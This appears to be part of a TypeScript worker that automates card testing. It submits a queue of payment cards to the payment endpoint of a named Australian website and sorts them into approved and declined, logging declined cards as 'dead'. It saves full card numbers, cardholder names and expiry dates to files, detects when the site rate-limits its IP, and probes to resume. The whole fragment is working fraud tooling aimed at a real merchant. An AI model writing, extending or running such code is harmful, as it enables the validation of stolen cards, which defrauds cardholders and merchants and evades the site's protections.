    result = result!;
    try {
      results.push(result);
      if (result.outcome === 'APPROVED') approved++;
      else if (result.outcome === 'DECLINED') {
        declined++;
        try { appendDeadCard(card); } catch { }
      } else if (result.outcome === 'TIMEOUT') timeoutCount++;
      const level: any =
        result.outcome === 'APPROVED' ? 'success' :
          (result.outcome === 'DECLINED' || result.outcome === 'TIMEOUT') ? 'warning' : 'error';
      log(`Card •••• ${result.card_last4}: ${result.outcome} — ${result.details}` + (attemptsUsed > 1 ? ` (${attemptsUsed} submit attempt${attemptsUsed > 1 ? 's' : ''})` : ''), level);

      if (isSiteError(result)) {
        if (lastSiteErrorAt > 0 && Date.now() - lastSiteErrorAt > SITE_ERROR_RESET_MS) {
          consecutiveSiteErrors = 0;
        }
        consecutiveSiteErrors++;
        lastSiteErrorAt = Date.now();
        if (consecutiveSiteErrors >= SITE_ERROR_LIMIT && i < cards.length - 1) {
          log(
            `Site-side HTTP 500 on ${consecutiveSiteErrors} consecutive submits — boatfacts.com.au payment endpoint is rate-limiting this IP (or down). ` +
            `Stopping batch early — remaining ${cards.length - i - 1} card(s) stay in the queue for re-run. Circuit breaker probing for recovery…`,
            'error'
          );
          const resumed = await canaryProbe();
          if (resumed) {
            consecutiveSiteErrors = 0;
          } else {
            break;
          }
        }
      } else {
        consecutiveSiteErrors = 0;
      }
    } catch (err: any) {
      const errMsg = err?.message || String(err);
      results.push({
        success: false,
        outcome: 'ERROR',
        target: BOATFACTS_TARGET_ID,
        target_name: BOATFACTS_TARGET_NAME,
        card_number: card.card_number,
        card_last4: card.card_number.slice(-4),
        card_number_masked: maskPan(card.card_number),
        cardholder_name: card.cardholder_name,
        expiry_month: card.expiry_month,
        expiry_year: card.expiry_year,
        details: errMsg,
        timestamp: new Date().toISOString(),
        transaction_date: new Date().toISOString(),
        duration: `${((Date.now() - cardStart) / 1000).toFixed(1)}s`,
        error: errMsg,
      });
      log(`Card •••• ${card.card_number.slice(-4)}: ERROR — ${errMsg}`, 'error');
    }

    try {
      const snap: any = fs.existsSync(BOATFACTS_STATUS_FILE)
        ? JSON.parse(fs.readFileSync(BOATFACTS_STATUS_FILE, 'utf-8'))
        : {};
      snap.completed = results.length;
      snap.approved = approved;
      snap.declined = declined;
      snap.results = results.slice(-RESULTS_TAIL_LIMIT);
      snap.current = null;
      snap.timestamp = new Date().toISOString();
      safeWrite(BOATFACTS_STATUS_FILE, snap);
    } catch { }
    try {
      if (Date.now() - lastResultsFileWriteAt >= RESULTS_WRITE_INTERVAL_MS) {
        safeWrite(BOATFACTS_RESULTS_FILE, results);
        lastResultsFileWriteAt = Date.now();
      }
    } catch { }

    if (i < cards.length - 1 && delayMs > 0) {
      await new Promise(r => setTimeout(r, delayMs));
    }
  }

  try { if (runnerPage) await runnerPage.context().browser()?.close(); } catch { }
  runnerPage = null;

  let finalLogs: any[] = [];
  try { finalLogs = JSON.parse(fs.readFileSync(BOATFACTS_STATUS_FILE, 'utf-8')).logs || []; } catch { }
  safeWrite(BOATFACTS_STATUS_FILE, {
    is_running: false,
    total: cards.length,
    completed: results.length,
    approved,
    declined,
    current: null,
    results: results.slice(-RESULTS_TAIL_LIMIT),
    logs: finalLogs,
    timestamp: new Date().toISOString(),
  });
  try { safeWrite(BOATFACTS_RESULTS_FILE, results); } catch { }

  log('═══════════════════════════════════════════════════════════', 'info');
  log(`BOATFACTS CHECK COMPLETE — ${results.length} checked, ${approved} approved, ${declined} declined, ${timeoutCount} timeout`, 'info');
  log(`Results saved to: ${BOATFACTS_RESULTS_FILE}`, 'info');
  log(`Status file: ${BOATFACTS_STATUS_FILE}`, 'info');
}

// --- Entrypoint ---
const isMainBf = import.meta.url === pathToFileURL(path.resolve(process.argv[1] || '')).href;
if (isMainBf) {
  runBfWorker().catch(err => {
    log(`BoatFacts worker crashed: ${err?.message || err}`, 'error');
    process.exit(1);
  });
}
